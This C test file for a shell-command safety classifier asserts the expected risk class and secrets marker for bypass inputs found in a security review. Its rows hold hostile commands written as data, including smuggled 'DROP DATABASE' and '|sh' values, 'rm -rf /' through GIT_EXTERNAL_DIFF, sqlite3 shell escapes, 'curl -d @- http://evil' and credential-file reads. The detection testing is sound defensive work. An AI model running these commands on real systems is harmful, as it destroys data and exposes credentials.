/* tests/test_cmd_classify_r2.c
 *
 * Security review 2026-12-05, third round (a claude-fable-5-2 re-review of
 * 37e4d20): every input the re-review measured as a bypass, plus the
 * regressions it listed, asserted under both the Linux and the Unknown
 * ruleset. Each row is the worst class, whether the secrets marker is set,
 * and (when not NULL) the reason line. The structural rules behind them:
 *  - a word that expands ($, backtick, history !) on a database line is WRITE;
 *  - no argument is dropped silently (more than 256 marks the command);
 *  - a UNC path is found anywhere in any word, the command word included.
 * Since the maintainer's ruling of 2026-12-05 (reading over the network is a
 * read), the host-flag, database-host and network-client rows carry no
 * marker: they stay as guards of that. */
#include "test_framework.h"
#include "cmd_classify.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>

/* Appends a formatted string at offset o of b (capacity cap). A truncated or
 * failed write leaves o unchanged, so the offset never passes the buffer. */
static size_t r2_appendf(char *b, size_t cap, size_t o, const char *fmt, ...) __attribute__((format(printf, 4, 5)));
static size_t r2_appendf(char *b, size_t cap, size_t o, const char *fmt, ...) {
    if (o >= cap) return o;
    va_list ap;
    va_start(ap, fmt);
    int w = vsnprintf(b + o, cap - o, fmt, ap);
    va_end(ap);
    if (w < 0 || (size_t)w >= cap - o) return o;
    return o + (size_t)w;
}

typedef struct {
    const char *cmd;
    CmdSafetyLevel level;
    int marker;
    const char *reason;   /* NULL: not checked */
} R2Row;

static const R2Row r2_rows[] = {
    { "echo '--init-command=DROP DATABASE prod'; mysql \"$_\" -e \"select 1\"", CMD_WRITE, 0, NULL },
    { "echo '-o|sh'; psql -At -c \"select 'id'\" db \"$_\"", CMD_WRITE, 0, NULL },
    { "echo -hevil.example; mysql $_ -e \"select 'data'\"", CMD_WRITE, 0, NULL },
    { "mysql -u !* -e \"select 1\"", CMD_WRITE, 0, NULL },
    { "echo --server=evil.example:6443; kubectl get pods $_", CMD_READ, 0, NULL },
    { "kubectl get pods -A -o wide --show-labels --no-headers -w -L a -L b -L c --insecure-skip-tls-verify --server evil.example:6443", CMD_READ, 0, NULL },
    { "systemctl status a b c d e f g h i j k l -H evil.example", CMD_READ, 0, NULL },
    { "docker ps -a -q -s -l --no-trunc -n 1 -f a=b -f c=d --host evil.example:2375", CMD_READ, 0, NULL },
    { "kubectl get -o yaml -n a -l b --show-kind --show-labels --no-headers --sort-by x --field-selector y secret x", CMD_SENSITIVE, 1, "reads stored secrets" },
    { "grep -e a -e b -e c -e d -e e -e f -e password f", CMD_SENSITIVE, 1, "reads credentials" },
    { "systemctl status x -lH evil", CMD_READ, 0, NULL },
    { "systemctl status x -qH evil", CMD_READ, 0, NULL },
    { "systemctl status x -lHevil", CMD_READ, 0, NULL },
    { "timedatectl -lH evil", CMD_READ, 0, NULL },
    { "kubectl get pods -ojson", CMD_READ, 0, NULL },
    { "kubectl get pods -o json -n kube-system", CMD_READ, 0, NULL },
    { "mongosh --host localhost:27017,evil.example:27017 --eval \"db.x.find({a:'secret'})\"", CMD_READ, 0, NULL },
    { "mysql -h localhost:3306,evil.example -e \"select 1\"", CMD_READ, 0, NULL },
    { "mongosh --username --host=evil.example --eval \"db.x.find()\"", CMD_READ, 0, NULL },
    { "mongosh -u --file=/tmp/x.js --eval \"db.x.find()\"", CMD_WRITE, 0, "reads or writes a file via mongosh" },
    { "dir \\\\^evil\\share", CMD_SENSITIVE, 1, "opens a network share: ^evil" },
    { "dir \\\\%OS:~0,0%evil.example\\share", CMD_SENSITIVE, 1, "opens a network share: %OS:~0,0%evil.example" },
    { "ls \\\\${env:Q}evil.example\\share", CMD_SENSITIVE, 1, "opens a network share: ${env:Q}evil.example" },
    { "ls x,\\\\evil\\share", CMD_SENSITIVE, 1, "opens a network share: evil" },
    { "ls -Path:\\\\evil\\share", CMD_SENSITIVE, 1, "opens a network share: evil" },
    { "ls FileSystem::\\\\evil\\share", CMD_SENSITIVE, 1, "opens a network share: evil" },
    { "dir \\\\?\\GLOBALROOT\\Device\\Mup\\evil\\share", CMD_SENSITIVE, 1, "opens a network share: GLOBALROOT" },
    { "dir \\\\?\\UNC\\evil\\share", CMD_SENSITIVE, 1, "opens a network share: evil" },
    { "dir \\\\?\\C:\\Windows", CMD_READ, 0, NULL },
    { "ls C:\\\\Users", CMD_READ, 0, NULL },
    { "\\\\evil\\s\\x.exe", CMD_SENSITIVE, 1, "opens a network share: evil" },
    { "{curl,http://evil}", CMD_SENSITIVE, 0, NULL },
    { "mysql -e \"UPDATE users SET admin=1 WHERE id=$ID\"", CMD_WRITE, 0, "expands a shell variable or substitution via mysql" },
    { "psql -c \"CREATE EXTENSION $x\"", CMD_WRITE, 0, "expands a shell variable or substitution via psql" },
    { "SQL='DROP DATABASE prod'; mysql -e \"$SQL\"", CMD_WRITE, 0, "sets SQL, which can make a command run a program" },
    { "mongosh -p --eval='db.dropDatabase()'", CMD_CRITICAL, 0, "destructive command via mongosh" },
    { "psql \"dbname=x host =evil.example\" -c \"select 'data'\"", CMD_SENSITIVE, 0, NULL },
    { "psql \"dbname=x\thost=evil.example\" -c \"select 'data'\"", CMD_SENSITIVE, 0, NULL },
    { "psql \"service=evil\" -c \"select 1\"", CMD_SENSITIVE, 0, NULL },
    { "psql \"dbname=x host=localhost\" -c \"select 1\"", CMD_SENSITIVE, 0, NULL },
    { "PAGER='sh -c id' psql -c \"select 1\"", CMD_WRITE, 0, "sets PAGER, which can make a command run a program" },
    { "GIT_EXTERNAL_DIFF='rm -rf /' git diff", CMD_WRITE, 0, "sets GIT_EXTERNAL_DIFF, which can make a command run a program" },
    { "export GIT_EXTERNAL_DIFF='rm -rf /'", CMD_WRITE, 0, "sets GIT_EXTERNAL_DIFF, which can make a command run a program" },
    { "env GIT_PAGER=cat git log", CMD_WRITE, 0, NULL },
    { "LANG=C ls", CMD_SENSITIVE, 0, NULL },
    { "TZ=UTC date", CMD_SENSITIVE, 0, NULL },
    { "chrt -f 1 ping evil", CMD_SENSITIVE, 0, NULL },
    { "taskset -c 0 ping evil", CMD_SENSITIVE, 0, NULL },
    { "flock /tmp/l ping evil", CMD_SENSITIVE, 0, NULL },
    { "builtin command ping evil", CMD_SENSITIVE, 0, NULL },
    { "chrt -f 1 psql -h evil -c \"select 1\"", CMD_SENSITIVE, 0, NULL },
    { "command -v curl", CMD_READ, 0, NULL },
    { "grep PermitRootLogin /etc/ssh/sshd_config", CMD_READ, 0, NULL },
    { "grep -v '^#' /etc/ssh/sshd_config", CMD_READ, 0, NULL },
    { "cat /etc/ssh/sshd_config", CMD_READ, 0, NULL },
    { "grep -r PermitRootLogin /etc/ssh", CMD_SENSITIVE, 1, "reads credentials" },
    { "grep x /etc/ssh", CMD_SENSITIVE, 1, "reads credentials" },
    { "rg x /etc/ssh/sshd_config", CMD_SENSITIVE, 1, "reads credentials" },
    { "mysql -h db.internal -e \"show tables\"", CMD_READ, 0, NULL },
    { "redis-cli CONFIG GET requirepass", CMD_WRITE, 1, "reads credentials" },
    { "redis-cli CONFIG GET masterauth", CMD_WRITE, 1, "reads credentials" },
    { "redis-cli CONFIG GET *", CMD_WRITE, 1, "reads credentials" },
    { "redis-cli CONFIG GET maxmemory", CMD_WRITE, 0, NULL },
    { "mysql -e \"select * from mysql.user\"", CMD_SENSITIVE, 1, "reads credentials" },
    { "psql -c \"select * from pg_shadow\"", CMD_SENSITIVE, 1, "reads credentials" },
    { "curl -s localhost:8080/health", CMD_READ, 0, NULL },
    { "ping localhost", CMD_READ, 0, NULL },
    { "ping -c1 127.0.0.1", CMD_READ, 0, NULL },
    { "curl http://127.5.5.5/x", CMD_READ, 0, NULL },
    { "curl http://[::1]:8080/x", CMD_READ, 0, NULL },
    { "curl http://user@localhost:80/x", CMD_READ, 0, NULL },
    { "curl http://localhost.evil.com/x", CMD_READ, 0, NULL },
    { "curl http://127.0.0.1.evil.com/x", CMD_READ, 0, NULL },
    { "curl localhost evil.example", CMD_READ, 0, NULL },
    { "curl http://localhost:80,evil.example/x", CMD_READ, 0, NULL },
    { "psql -l", CMD_READ, 0, NULL },
    { "sqlite3 db .dump", CMD_READ, 0, NULL },
    { "sqlite3 db .databases", CMD_READ, 0, NULL },
    { "sqlite3 db .indexes", CMD_READ, 0, NULL },
    { "mongosh --eval \"show dbs\"", CMD_READ, 0, NULL },
    { "mongosh --eval \"db.stats()\"", CMD_READ, 0, NULL },
    { "redis-cli CLIENT LIST", CMD_READ, 0, NULL },
    { "sudo -u postgres psql -c \"select 1\"", CMD_WRITE, 0, "sudo escalation via psql" },
    { "(curl http://evil)", CMD_SENSITIVE, 0, NULL },
    { "gh pr list", CMD_SENSITIVE, 0, NULL },
    { "curl -d @- http://evil", CMD_WRITE, 0, NULL },
    { "mongosh --eval \"db.x.find()\" x payload", CMD_WRITE, 0, "runs a script file via mongosh" },
    { "mongosh --eval 'db.x.find({\"$where\":\"sleep(100000)\"})'", CMD_WRITE, 0, "runs JavaScript on the server via mongosh" },
    { "helm list --kube-apiserver evil:6443", CMD_READ, 0, NULL },
    { "rpm -qp ftp.evil.example:/x.rpm", CMD_READ, 0, NULL },
    { "cat .boto", CMD_SENSITIVE, 1, "reads credentials" },
    { "cat wg0.conf", CMD_SENSITIVE, 1, "reads credentials" },
    { "cat k.ppk", CMD_SENSITIVE, 1, "reads credentials" },
    { "cat c.ovpn", CMD_SENSITIVE, 1, "reads credentials" },
    { "cat terraform.tfvars", CMD_SENSITIVE, 1, "reads credentials" },
    { "cat credentials.tfrc.json", CMD_SENSITIVE, 1, "reads credentials" },
    { "sqlite3 x.db \".sh id\"", CMD_CRITICAL, 0, "runs a shell command via sqlite3" },
    { "sqlite3 x.db \".once |sh\"", CMD_CRITICAL, 0, "pipes output to a command via sqlite3" },
    { "git status", CMD_READ, 0, NULL },
    { "git log", CMD_READ, 0, NULL },
    { "npm ls", CMD_READ, 0, NULL },
    { "pip list", CMD_READ, 0, NULL },
    { "kubectl get pods", CMD_READ, 0, NULL },
    { "grep -r TODO src", CMD_READ, 0, NULL },
    { "cat /etc/ssh/sshd_config", CMD_READ, 0, NULL },
    { "ls -la", CMD_READ, 0, NULL },
    { "ps aux", CMD_READ, 0, NULL },
    { "df -h", CMD_READ, 0, NULL },
    { "mysql -e \"show tables\"", CMD_READ, 0, NULL },
    { "psql -c \"select count(*) from t\"", CMD_READ, 0, NULL },
    { "curl -s localhost:8080/health", CMD_READ, 0, NULL },
    { "ping -c1 127.0.0.1", CMD_READ, 0, NULL },
    { NULL, CMD_READ, 0, NULL }
};

static int r2_check(const char *cmd, CmdPlatform plat, CmdSafetyLevel level, int marker,
                    const char *reason)
{
    char r[CMD_REASON_MAX * 2];
    r[0] = '\0';
    unsigned m = cmd_classify_mask_session_ex(cmd, plat, 0, r, sizeof r);
    CmdSafetyLevel worst = CMD_READ;
    for (int i = 0; i < 4; i++)
        if (m & CMD_MASK_OF(i)) worst = (CmdSafetyLevel)i;
    int got = (m & CMD_MASK_SECRETS) != 0;
    int ok = worst == level && got == marker && (!reason || strcmp(r, reason) == 0);
    if (!ok)
        printf("  r2 mismatch: [%s] platform %d: class %d marker %d reason \"%s\"; want %d %d%s%s\n",
               cmd, (int)plat, (int)worst, got, r, (int)level, marker, reason ? " " : "",
               reason ? reason : "");
    return ok;
}

int test_r2_every_reviewed_input_both_rulesets(void) {
    TEST_BEGIN();
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    int bad = 0;
    for (int i = 0; r2_rows[i].cmd; i++)
        for (int k = 0; k < 2; k++)
            if (!r2_check(r2_rows[i].cmd, plats[k], r2_rows[i].level, r2_rows[i].marker,
                          r2_rows[i].reason))
                bad++;
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* The argument list is never cut: a host flag or a secret pattern past the
 * 256th argument is still seen, and a line longer than the limit is marked. */
int test_r2_no_argument_is_dropped(void) {
    TEST_BEGIN();
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    char *buf = (char *)malloc(4096);
    ASSERT_NOT_NULL(buf);
    int bad = 0;
    for (int k = 0; k < 2; k++) {
        size_t o = (size_t)snprintf(buf, 4096, "systemctl status");
        for (int i = 0; i < 100; i++) o = r2_appendf(buf, 4096, o, " u%d", i);
        snprintf(buf + o, 4096 - o, " -H evil.example");
        if (!r2_check(buf, plats[k], CMD_READ, 0, NULL)) bad++;

        o = (size_t)snprintf(buf, 4096, "grep");
        for (int i = 0; i < 60; i++) o = r2_appendf(buf, 4096, o, " -e a%d", i);
        snprintf(buf + o, 4096 - o, " -e password f");
        if (!r2_check(buf, plats[k], CMD_SENSITIVE, 1, "reads credentials")) bad++;

        /* more than the limit: marked, whatever it is */
        o = (size_t)snprintf(buf, 4096, "ls");
        for (int i = 0; i < 300; i++) o = r2_appendf(buf, 4096, o, " a");
        if (!r2_check(buf, plats[k], CMD_SENSITIVE, 1, "too many arguments to check")) bad++;
    }
    free(buf);
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* Loopback or not, a network read carries no marker (maintainer, 2026-12-05). */
int test_r2_loopback_is_the_whole_value(void) {
    TEST_BEGIN();
    static const char *const local[] = {
        "psql -h localhost -c \"select 1\"", "psql -h 127.0.0.1 -c \"select 1\"",
        "mysql -h localhost:3306 -e \"select 1\"", "mysql -h ::1 -e \"select 1\"",
        "redis-cli -h 127.0.0.1 GET k", "mongosh --host localhost:27017 --eval \"db.x.find()\"",
        "PGHOST=localhost psql -c \"select 1\"", NULL
    };
    static const char *const remote[] = {
        "curl http://localhost/x", "curl http://LOCALHOST:8080/x", "curl http://127.0.0.1/x",
        "curl http://127.255.255.254:9/x", "curl http://[::1]/x", "curl http://[::1]:8080/x",
        "curl localhost:8080", "curl 127.0.0.1", "ping 127.0.0.2", "ping6 ::1",
        "curl http://localhost.evil.example/x", "curl http://127.0.0.1.evil.example/x",
        "curl http://127.0.0/x", "curl http://1270.0.0.1/x", "curl http://localhost:80x/x",
        "curl http://[::2]/x", "curl http://localhost,evil/x", "curl http://localhostx/",
        "mysql -h localhost,evil -e \"select 1\"", "psql -h 127.0.0.1,evil -c \"select 1\"",
        "mysql -h 128.0.0.1 -e \"select 1\"", "redis-cli -h localhost.evil GET k", NULL
    };
    int bad = 0;
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    for (int k = 0; k < 2; k++) {
        for (int i = 0; local[i]; i++) {
            unsigned m = cmd_classify_mask_session_ex(local[i], plats[k], 0, NULL, 0);
            if (m & CMD_MASK_SECRETS) { printf("  loopback marked: [%s]\n", local[i]); bad++; }
        }
        for (int i = 0; remote[i]; i++) {
            unsigned m = cmd_classify_mask_session_ex(remote[i], plats[k], 0, NULL, 0);
            if (m & CMD_MASK_SECRETS) { printf("  remote marked: [%s]\n", remote[i]); bad++; }
        }
    }
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* A word the shell rewrites on a database line is never READ. */
int test_r2_db_unsafe_words(void) {
    TEST_BEGIN();
    static const char *const words[] = {
        "mysql $_ -e \"select 1\"", "mysql \"$X\" -e \"select 1\"", "mysql `echo a` -e \"select 1\"",
        "mysql -h $H -e \"select 1\"", "mysql --host=$H -e \"select 1\"",
        "psql -d $D -c \"select 1\"", "psql $_ -c \"select 1\"", "psql -U !$ -c \"select 1\"",
        "redis-cli GET $k", "redis-cli -h $h GET k", "mongosh $_ --eval \"db.x.find()\"",
        "sqlite3 $db \"select 1\"", "mysql -e \"select $x\"", "mysql -e \"select !x\"",
        NULL
    };
    static const char *const fine[] = {
        "mysql -e 'select \"$x\"'", "mysql -e \"select 1 where a != 1\"",
        "mysql -p$PW -e \"select 1\"", "mysql --password=$PW -e \"select 1\"",
        NULL
    };
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    int bad = 0;
    for (int k = 0; k < 2; k++) {
        for (int i = 0; words[i]; i++)
            if (cmd_classify(words[i], plats[k]) < CMD_WRITE) {
                printf("  unsafe word not WRITE: [%s]\n", words[i]);
                bad++;
            }
        for (int i = 0; fine[i]; i++)
            if (cmd_classify(fine[i], plats[k]) != CMD_READ) {
                printf("  harmless word not READ: [%s]\n", fine[i]);
                bad++;
            }
    }
    ASSERT_EQ(bad, 0);
    TEST_END();
}
